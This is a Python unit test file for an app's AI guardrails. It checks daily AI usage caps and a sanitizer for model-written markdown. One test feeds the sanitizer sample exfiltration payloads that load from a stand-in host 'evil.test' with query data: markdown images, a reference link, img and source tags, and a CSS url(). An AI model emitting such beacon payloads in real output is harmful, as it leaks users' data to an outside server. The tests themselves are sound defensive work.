import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from core import ai_usage
from core.invitations import Invitations
from core.model_markdown import sanitize
from database import Database, reset_current_user_id, set_current_user_id

class Studio285AIGuardrailTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.db = Database(str(Path(self.tmp.name) / "test.db"))
        self.db.init()
        self.owner = self.db.create_user("owner@example.test", "Owner", "x", role="admin")
        self.user = self.db.create_user("user@example.test", "User", "x")
        invite = Invitations(self.db).create("kitchen", "user@example.test", "User", self.owner)
        Invitations(self.db).accept(invite["token"], "user@example.test", self.user)
        ai_usage.configure(self.db)

    def tearDown(self):
        ai_usage.configure(None)
        if self.db.conn: self.db.conn.close()
        self.tmp.cleanup()

    def test_global_cap_reserves_calls_and_records_denial(self):
        token = set_current_user_id(self.user)
        try:
            with patch.dict(os.environ, {ai_usage.GLOBAL_LIMIT_ENV: "1"}):
                ai_usage.check()
                ai_usage.record("anthropic", "claude-sonnet-5-5", 10, 2)
                with self.assertRaisesRegex(ai_usage.DailyAILimitReached, "shared AI allowance"):
                    ai_usage.check()
            row = self.db.connect().execute("SELECT calls FROM ai_daily_usage WHERE user_id=?", (self.user,)).fetchone()
            self.assertEqual(1, row[0])
            reason = self.db.connect().execute("SELECT reason FROM ai_daily_denials").fetchone()[0]
            self.assertEqual("global_limit", reason)
        finally:
            reset_current_user_id(token)

    def test_unset_or_invalid_global_cap_fails_closed_but_owner_is_unchanged(self):
        token = set_current_user_id(self.user)
        try:
            with patch.dict(os.environ, {}, clear=True):
                with self.assertRaises(ai_usage.DailyAILimitReached): ai_usage.check()
        finally:
            reset_current_user_id(token)
        token = set_current_user_id(self.owner)
        try:
            with patch.dict(os.environ, {ai_usage.GLOBAL_LIMIT_ENV: "not-a-number"}): ai_usage.check()
        finally:
            reset_current_user_id(token)

    def test_model_markdown_removes_external_loads_and_keeps_safe_content(self):
        unsafe = """Hello [site](https://example.test) ![secret](https://evil.test/x?q=data)
![ref][steal]\n[steal]: https://evil.test/pixel
<img src=https://evil.test/x><source srcset='https://evil.test/y'>
<style>.x{background:url(https://evil.test/z)}</style>"""
        cleaned = sanitize(unsafe)
        self.assertIn("[site](https://example.test)", cleaned)
        self.assertNotIn("![", cleaned)
        self.assertNotIn("<img", cleaned.lower())
        self.assertNotIn("<source", cleaned.lower())
        self.assertNotIn("url(", cleaned.lower())
        self.assertIn("![photo](/media/file/abc123)", sanitize("![photo](/media/file/abc123)"))

if __name__ == "__main__":
    unittest.main()
